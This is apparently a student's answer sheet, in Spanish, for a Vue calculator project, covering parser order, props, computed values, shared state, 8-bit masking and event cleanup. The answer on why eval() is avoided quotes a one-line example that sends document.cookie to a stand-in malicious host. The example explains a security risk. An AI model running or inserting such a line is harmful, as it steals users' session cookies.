# Respuestas · Calculadora Neón

## 1. Explica, con el ejemplo `2+3*4`, en qué orden se llaman las funciones de tu analizador y por qué el resultado es 14 y no 20.

Las funciones se llaman en este orden: expresion, termino, unario, potencia, postfijo y primario. expresion hace las sumas y termino las multiplicaciones. Termino calcula primero 3*4 = 12 y después expresion suma 2 + 12 = 14.

## 2. ¿Por qué no se usa `eval()`? Escribe un ejemplo de texto que sería peligroso pasarle a `eval` en una web.

Porque eval ejecuta cualquier código, no solo cuentas, y alguien podría usarlo para robar datos. Por ejemplo: fetch('https://web-mala.com/?c=' + document.cookie).

## 3. ¿Qué datos recibe `BotonCalc` por props y qué emite? ¿Por qué el botón no modifica él mismo la expresión?

Recibe etiqueta, tipo y desactivado. Al hacer clic emite pulsar con emit('pulsar'). No cambia la expresión porque el botón solo avisa, y así puedo usar el mismo botón en todos los teclados.

## 4. ¿Qué diferencia hay entre la vista previa (un `computed`) y el resultado guardado al pulsar `=`? ¿Cuándo se recalcula el `computed`?

Es un computed y se recalcula sola cuando cambia la expresión, el ángulo (DEG/RAD) o Ans. La vista previa cambia mientras escribo, y el resultado solo se guarda al pulsar =.

## 5. ¿Cómo consigues que la memoria y el historial sean los mismos en todos los modos?

Porque const memoria = ref(0) está fuera de la función useMemoria(). Así solo se crea una vez y todos los modos usan la misma. El historial funciona igual.

## 6. En BYTE, ¿por qué 255 y −1 son el mismo valor? ¿Qué hace exactamente la máscara después de una operación?

Porque los dos se escriben igual con 8 bits: 1111 1111. Sin signo es 255 y con signo es −1, porque 255 − 256 = −1. La máscara se queda solo con los 8 bits y quita los que sobran: 255 + 1 da 0.

## 7. ¿Por qué hay que quitar el `keydown` en `onUnmounted`? ¿Qué pasaría si no se quitara?

Porque el evento está puesto en window y sigue funcionando aunque el componente ya no esté. Si el componente se volviera a crear, cada tecla podría escribirse dos veces.